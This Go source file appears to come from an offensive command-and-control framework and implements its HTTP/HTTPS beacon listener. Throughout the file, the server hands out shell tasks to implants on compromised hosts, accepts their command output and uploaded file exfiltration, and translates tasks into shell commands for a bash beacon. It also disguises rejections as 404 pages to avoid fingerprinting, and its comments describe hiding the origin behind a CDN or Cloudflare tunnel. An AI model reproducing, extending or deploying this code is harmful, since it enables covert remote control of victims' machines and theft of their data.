package c2

import (
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"crypto/subtle"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"io"
	"math/big"
	mrand "math/rand"
	"net"
	"net/http"
	"os"
	"strings"
	"sync"
	"time"

	"github.com/Autumn-27/artex/db"
)

// HTTPBeaconListener is the polling channel: the implant POSTs /check_in
// (token + body), learns whether tasks wait, GETs /tasks, runs them, POSTs
// /result (and /upload for binary blobs). Asynchronous, batchable, survives
// egress firewalls that only allow HTTP — and can sit behind a CDN/proxy
// (the listener is just HTTP), which is the channel that hides origin.
//
// Two client dialects share the endpoints:
//   - encrypted: body = base64(nonce||AES-GCM(json)) — the phase-3 compiled
//     beacon. Content-Type application/octet-stream.
//   - plaintext: plain JSON in / line protocol out — the curl one-liner
//     (Accept: application/json or curl UA). Line protocol for /tasks:
//     "task_id|task_type|base64(payload_json)" one task per line — pure bash
//     can parse it without jq.
type HTTPBeaconListener struct {
	rec     *db.C2Listener
	cfg     *ListenerConfig
	manager *Manager
	logger  Logger
	useTLS  bool

	srv     *http.Server
	mu      sync.Mutex
	stopCh  chan struct{}
	stopped bool
}

// NewHTTPBeaconListener is the http_beacon factory.
func NewHTTPBeaconListener(ctx ListenerCreationCtx) (Listener, error) {
	return &HTTPBeaconListener{
		rec: ctx.Listener, cfg: ctx.Config, manager: ctx.Manager,
		logger: ctx.Logger, stopCh: make(chan struct{}),
	}, nil
}

// NewHTTPSBeaconListener is the https_beacon factory (self-signed by default).
func NewHTTPSBeaconListener(ctx ListenerCreationCtx) (Listener, error) {
	return &HTTPBeaconListener{
		rec: ctx.Listener, cfg: ctx.Config, manager: ctx.Manager,
		logger: ctx.Logger, useTLS: true, stopCh: make(chan struct{}),
	}, nil
}

// Type returns the listener type string.
func (l *HTTPBeaconListener) Type() string {
	if l.useTLS {
		return string(ListenerTypeHTTPSBeacon)
	}
	return string(ListenerTypeHTTPBeacon)
}

// Start boots the HTTP server.
func (l *HTTPBeaconListener) Start() error {
	mux := http.NewServeMux()
	mux.HandleFunc(l.cfg.BeaconCheckInPath, l.handleCheckIn)
	mux.HandleFunc(l.cfg.BeaconTasksPath, l.handleTasks)
	mux.HandleFunc(l.cfg.BeaconResultPath, l.handleResult)
	mux.HandleFunc(l.cfg.BeaconUploadPath, l.handleUpload)

	addr := fmt.Sprintf("%s:%d", l.rec.BindHost, l.rec.BindPort)
	l.srv = &http.Server{
		Addr:              addr,
		Handler:           mux,
		ReadHeaderTimeout: 15 * time.Second,
		ReadTimeout:       60 * time.Second,
		WriteTimeout:      120 * time.Second,
		IdleTimeout:       300 * time.Second,
	}
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		if isAddrInUse(err) {
			return ErrPortInUse
		}
		return err
	}
	if l.useTLS {
		tlsConfig, err := l.buildTLSConfig()
		if err != nil {
			_ = ln.Close()
			return fmt.Errorf("build TLS config: %w", err)
		}
		l.srv.TLSConfig = tlsConfig
		go func() {
			if err := l.srv.ServeTLS(ln, "", ""); err != nil && !errors.Is(err, http.ErrServerClosed) {
				l.logger.Warnf("https_beacon ServeTLS exited: %v", err)
			}
		}()
	} else {
		go func() {
			if err := l.srv.Serve(ln); err != nil && !errors.Is(err, http.ErrServerClosed) {
				l.logger.Warnf("http_beacon Serve exited: %v", err)
			}
		}()
	}
	return nil
}

// Stop shuts the server down.
func (l *HTTPBeaconListener) Stop() error {
	l.mu.Lock()
	if l.stopped {
		l.mu.Unlock()
		return nil
	}
	l.stopped = true
	close(l.stopCh)
	l.mu.Unlock()
	if l.srv != nil {
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		_ = l.srv.Shutdown(ctx)
	}
	return nil
}

// ---------------------------------------------------------------------------
// handlers
// ---------------------------------------------------------------------------

func (l *HTTPBeaconListener) handleCheckIn(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if !l.checkImplantToken(r) {
		l.disguisedReject(w)
		return
	}
	body, err := io.ReadAll(http.MaxBytesReader(w, r.Body, 1<<20))
	if err != nil {
		http.Error(w, "read failed", http.StatusBadRequest)
		return
	}

	// encrypted first, plaintext JSON as fallback (curl oneliner)
	var req ImplantCheckInRequest
	plaintext, decErr := DecryptAESGCM(l.rec.EncryptionKey, string(body))
	if decErr == nil {
		if err := json.Unmarshal(plaintext, &req); err != nil {
			l.disguisedReject(w)
			return
		}
	} else if err := json.Unmarshal(body, &req); err != nil {
		l.disguisedReject(w)
		return
	}

	if req.UserAgent == "" {
		req.UserAgent = r.UserAgent()
	}
	if req.SleepSeconds <= 0 {
		req.SleepSeconds = l.cfg.DefaultSleep
		if req.SleepSeconds <= 0 {
			req.SleepSeconds = 5
		}
	}
	// curl clients may not fill identity fields: derive a stable uuid from the
	// peer IP + the per-run session token, so the same origin keeps one session.
	// Behind the CF tunnel every connection arrives from local cloudflared, so
	// the real peer IP only exists in the edge-injected headers — trusted only
	// when RemoteAddr is loopback (a direct implant cannot spoof that).
	host := beaconClientIP(r)
	sessionToken := r.Header.Get("X-Session-Token")
	if strings.TrimSpace(req.ImplantUUID) == "" {
		req.ImplantUUID = "curl_" + httpIdentityHash(host+l.rec.ID+sessionToken)
	}
	if strings.TrimSpace(req.Hostname) == "" {
		req.Hostname = "curl_" + host
	}
	if strings.TrimSpace(req.InternalIP) == "" {
		req.InternalIP = host
	}
	if strings.TrimSpace(req.ExternalIP) == "" {
		req.ExternalIP = host // as seen by the server; a CDN/proxy in front means "edge IP"
	}
	if strings.TrimSpace(req.OS) == "" {
		req.OS = "unknown"
	}
	if strings.TrimSpace(req.Arch) == "" {
		req.Arch = "unknown"
	}
	bound, bindErr := l.manager.DB().BindC2HTTPIdentity(l.rec.ID, req.ImplantUUID, sessionToken)
	if bindErr != nil || !bound {
		l.disguisedReject(w)
		return
	}
	session, err := l.manager.IngestCheckIn(l.rec.ID, req)
	if err != nil {
		http.Error(w, "ingest failed", http.StatusInternalServerError)
		return
	}
	queued, _ := l.manager.DB().ListC2Tasks(db.ListC2TasksFilter{
		SessionID: session.ID,
		Status:    string(TaskQueued),
		Limit:     1,
	})
	resp := ImplantCheckInResponse{
		SessionID:  session.ID,
		NextSleep:  session.SleepSeconds,
		NextJitter: session.JitterPercent,
		HasTasks:   len(queued) > 0,
		ServerTime: time.Now().UnixMilli(),
	}
	if decErr != nil { // plaintext dialect
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(resp)
		return
	}
	l.writeEncrypted(w, resp)
}

func (l *HTTPBeaconListener) handleTasks(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if !l.checkImplantToken(r) {
		l.disguisedReject(w)
		return
	}
	sessionID := r.URL.Query().Get("session_id")
	if sessionID == "" {
		l.disguisedReject(w)
		return
	}
	session, err := l.manager.DB().GetC2Session(sessionID)
	if err != nil || session == nil || session.ListenerID != l.rec.ID ||
		!l.authenticatesSession(r, session) {
		l.disguisedReject(w)
		return
	}
	// Any authenticated implant contact is a heartbeat: early beacons polled
	// /tasks without re-checking in, and the watchdog reaped live sessions.
	_ = l.manager.DB().TouchC2Session(sessionID, string(SessionActive), time.Now())
	envelopes, err := l.manager.PopTasksForBeacon(sessionID, 10)
	if err != nil {
		http.Error(w, "pop tasks failed", http.StatusInternalServerError)
		return
	}
	if l.isPlaintextClient(r) {
		// Line protocol: task_id|task_type|b64(payload_json)|b64(command).
		// The 4th field duplicates payload.command pre-escaped, so a pure-bash
		// beacon decodes it directly instead of parsing JSON. Task types the
		// bash beacon cannot speak natively (download/upload/pwd/ls/ps/cd) are
		// translated server-side into an equivalent exec command — the beacon
		// only ever needs exec/shell/exit.
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		for _, env := range envelopes {
			taskType := env.TaskType
			cmd, _ := env.Payload["command"].(string)
			switch TaskType(taskType) {
			case TaskTypeExec, TaskTypeShell:
				// native: pass through
			case TaskTypeExit:
				// The bash beacon executes tasks inside a subshell, so a bare
				// `exit 0` never kills the outer poll loop — the reason a
				// killed session used to resurrect seconds later. Kill the
				// recorded beacon PID instead; works for every deployed
				// dialect, old templates included.
				if session != nil && session.PID > 0 {
					taskType = string(TaskTypeExec)
					cmd = fmt.Sprintf("kill -9 %d 2>/dev/null", session.PID)
				}
			default:
				translated, ok := buildTCPCommand(TaskType(taskType), env.Payload)
				if !ok {
					// unspeakable over this dialect (screenshot etc.): fail it
					// now instead of leaving it stuck in sent forever.
					failed := string(TaskFailed)
					now := time.Now()
					errMsg := "task type " + taskType + " is not supported by the plaintext beacon dialect"
					_, _ = l.manager.DB().UpdateC2Task(env.TaskID, db.C2TaskUpdate{Status: &failed, Error: &errMsg, CompletedAt: &now})
					continue
				}
				taskType = string(TaskTypeExec)
				cmd = translated
			}
			payload := "{}"
			if len(env.Payload) > 0 {
				if b, err := json.Marshal(env.Payload); err == nil {
					payload = string(b)
				}
			}
			fmt.Fprintf(w, "%s|%s|%s|%s\n",
				env.TaskID, taskType,
				base64.StdEncoding.EncodeToString([]byte(payload)),
				base64.StdEncoding.EncodeToString([]byte(cmd)))
		}
		return
	}
	if envelopes == nil {
		envelopes = []TaskEnvelope{}
	}
	l.writeEncrypted(w, map[string]interface{}{"tasks": envelopes})
}

func (l *HTTPBeaconListener) handleResult(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if !l.checkImplantToken(r) {
		l.disguisedReject(w)
		return
	}
	body, err := io.ReadAll(http.MaxBytesReader(w, r.Body, 64<<20))
	if err != nil {
		http.Error(w, "read failed", http.StatusBadRequest)
		return
	}
	var report TaskResultReport
	plaintext, decErr := DecryptAESGCM(l.rec.EncryptionKey, string(body))
	if decErr == nil {
		if err := json.Unmarshal(plaintext, &report); err != nil {
			l.disguisedReject(w)
			return
		}
	} else if err := json.Unmarshal(body, &report); err != nil {
		l.disguisedReject(w)
		return
	}
	if err := l.manager.IngestTaskResultFromListener(l.rec.ID, report); err != nil {
		http.Error(w, "ingest result failed", http.StatusInternalServerError)
		return
	}
	if decErr != nil {
		w.Header().Set("Content-Type", "application/json")
		_, _ = fmt.Fprint(w, `{"ok":"1"}`)
		return
	}
	l.writeEncrypted(w, map[string]string{"ok": "1"})
}

// handleUpload stores a binary blob the implant pushes up (a download task's
// file content), keyed by task id under <storage>/uploads/.
func (l *HTTPBeaconListener) handleUpload(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	if !l.checkImplantToken(r) {
		l.disguisedReject(w)
		return
	}
	taskID := r.URL.Query().Get("task_id")
	if taskID == "" {
		l.disguisedReject(w)
		return
	}
	task, err := l.manager.DB().GetC2Task(taskID)
	if err != nil || task == nil {
		l.disguisedReject(w)
		return
	}
	session, err := l.manager.DB().GetC2Session(task.SessionID)
	if err != nil || !l.authenticatesSession(r, session) {
		l.disguisedReject(w)
		return
	}
	body, err := io.ReadAll(http.MaxBytesReader(w, r.Body, 256<<20))
	if err != nil {
		http.Error(w, "read failed", http.StatusBadRequest)
		return
	}
	plaintext, decErr := DecryptAESGCM(l.rec.EncryptionKey, string(body))
	if decErr != nil {
		if b64, b64err := base64.StdEncoding.DecodeString(string(body)); b64err == nil {
			plaintext = b64 // plaintext dialect: raw base64 body
		} else {
			l.disguisedReject(w)
			return
		}
	}
	dir, dst, err := uploadPathForTask(l.manager.StorageDir(), taskID)
	if err != nil {
		l.disguisedReject(w)
		return
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		http.Error(w, "mkdir failed", http.StatusInternalServerError)
		return
	}
	if err := os.WriteFile(dst, plaintext, 0o644); err != nil {
		http.Error(w, "save failed", http.StatusInternalServerError)
		return
	}
	if decErr != nil {
		w.Header().Set("Content-Type", "application/json")
		_, _ = fmt.Fprint(w, `{"ok":1}`)
		return
	}
	l.writeEncrypted(w, map[string]interface{}{"ok": 1, "size": len(plaintext)})
}

// ---------------------------------------------------------------------------
// auth / output helpers
// ---------------------------------------------------------------------------

// beaconClientIP resolves the implant's real IP: CF-Connecting-IP (or the
// first X-Forwarded-For hop) when the request arrived through local forwarding
// (the cloudflared tunnel via loopback, or docker-proxy via the bridge network
// — both RFC1918 sources), otherwise the socket peer. A direct implant cannot
// spoof the header: its RemoteAddr is its own public address.
func beaconClientIP(r *http.Request) string {
	peer, _, _ := net.SplitHostPort(r.RemoteAddr)
	if pip := net.ParseIP(peer); pip != nil && (pip.IsLoopback() || pip.IsPrivate()) {
		if v := strings.TrimSpace(r.Header.Get("CF-Connecting-IP")); v != "" {
			return firstIPList(v)
		}
		if v := strings.TrimSpace(r.Header.Get("X-Forwarded-For")); v != "" {
			return firstIPList(v)
		}
	}
	return peer
}

func firstIPList(v string) string {
	if i := strings.IndexByte(v, ','); i >= 0 {
		v = v[:i]
	}
	return strings.TrimSpace(v)
}

// authenticatesSession verifies the caller holds the session's bound token.
func (l *HTTPBeaconListener) authenticatesSession(r *http.Request, session *db.C2Session) bool {
	if session == nil || session.ListenerID != l.rec.ID {
		return false
	}
	ok, err := l.manager.DB().VerifyC2HTTPIdentity(l.rec.ID, session.ImplantUUID, r.Header.Get("X-Session-Token"))
	return err == nil && ok
}

// checkImplantToken constant-time compares X-Implant-Token (or Cookie).
func (l *HTTPBeaconListener) checkImplantToken(r *http.Request) bool {
	got := r.Header.Get("X-Implant-Token")
	if got == "" {
		got = r.Header.Get("Cookie")
	}
	expected := l.rec.ImplantToken
	if got == "" || expected == "" {
		return false
	}
	return subtle.ConstantTimeCompare([]byte(got), []byte(expected)) == 1
}

// disguisedReject answers 404 HTML so the endpoint doesn't fingerprint as a C2.
func (l *HTTPBeaconListener) disguisedReject(w http.ResponseWriter) {
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.WriteHeader(http.StatusNotFound)
	_, _ = fmt.Fprint(w, "<html><body><h1>404 Not Found</h1></body></html>")
}

// writeEncrypted marshals, AES-GCM seals and writes.
func (l *HTTPBeaconListener) writeEncrypted(w http.ResponseWriter, payload interface{}) {
	body, err := json.Marshal(payload)
	if err != nil {
		http.Error(w, "encode failed", http.StatusInternalServerError)
		return
	}
	enc, err := EncryptAESGCM(l.rec.EncryptionKey, body)
	if err != nil {
		http.Error(w, "encrypt failed", http.StatusInternalServerError)
		return
	}
	w.Header().Set("Content-Type", "application/octet-stream")
	_, _ = w.Write([]byte(enc))
}

// buildTLSConfig: operator cert pair, else ephemeral self-signed.
func (l *HTTPBeaconListener) buildTLSConfig() (*tls.Config, error) {
	if l.cfg.TLSCertPath != "" && l.cfg.TLSKeyPath != "" {
		cert, err := tls.LoadX509KeyPair(l.cfg.TLSCertPath, l.cfg.TLSKeyPath)
		if err == nil {
			return &tls.Config{Certificates: []tls.Certificate{cert}, MinVersion: tls.VersionTLS12}, nil
		}
		l.logger.Warnf("load TLS cert failed (%v), falling back to self-signed", err)
	}
	cert, err := generateSelfSignedCert(l.rec.Name)
	if err != nil {
		return nil, err
	}
	return &tls.Config{Certificates: []tls.Certificate{cert}, MinVersion: tls.VersionTLS12}, nil
}

func generateSelfSignedCert(cn string) (tls.Certificate, error) {
	priv, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return tls.Certificate{}, err
	}
	serial, _ := rand.Int(rand.Reader, big.NewInt(1<<62))
	tmpl := &x509.Certificate{
		SerialNumber: serial,
		Subject:      pkix.Name{CommonName: cn},
		NotBefore:    time.Now().Add(-1 * time.Hour),
		NotAfter:     time.Now().Add(365 * 24 * time.Hour),
		KeyUsage:     x509.KeyUsageDigitalSignature,
		ExtKeyUsage:  []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		IPAddresses:  []net.IP{net.ParseIP("127.0.0.1")},
		DNSNames:     []string{"localhost"},
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &priv.PublicKey, priv)
	if err != nil {
		return tls.Certificate{}, err
	}
	keyDER, err := x509.MarshalECPrivateKey(priv)
	if err != nil {
		return tls.Certificate{}, err
	}
	certPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})
	keyPEM := pem.EncodeToMemory(&pem.Block{Type: "EC PRIVATE KEY", Bytes: keyDER})
	return tls.X509KeyPair(certPEM, keyPEM)
}

// uploadPathForTask (in manager.go) bounds the task ids used in filesystem
// paths; this listener only calls it.

func httpIdentityHash(s string) string {
	h := sha256.Sum256([]byte(s))
	return hex.EncodeToString(h[:16])
}

// isPlaintextClient: JSON content/accept or a curl UA ⇒ line-protocol dialect.
func (l *HTTPBeaconListener) isPlaintextClient(r *http.Request) bool {
	ct := r.Header.Get("Content-Type")
	accept := r.Header.Get("Accept")
	return strings.Contains(ct, "application/json") ||
		strings.Contains(accept, "application/json") ||
		strings.Contains(r.UserAgent(), "curl/")
}

// ApplyJitter returns base ± jitter% as a duration.
func ApplyJitter(baseSec, jitterPercent int) time.Duration {
	if baseSec <= 0 {
		return 0
	}
	if jitterPercent <= 0 {
		return time.Duration(baseSec) * time.Second
	}
	if jitterPercent > 100 {
		jitterPercent = 100
	}
	delta := mrand.Intn(2*jitterPercent+1) - jitterPercent // [-j, +j]
	factor := 1.0 + float64(delta)/100.0
	return time.Duration(float64(baseSec)*factor) * time.Second
}
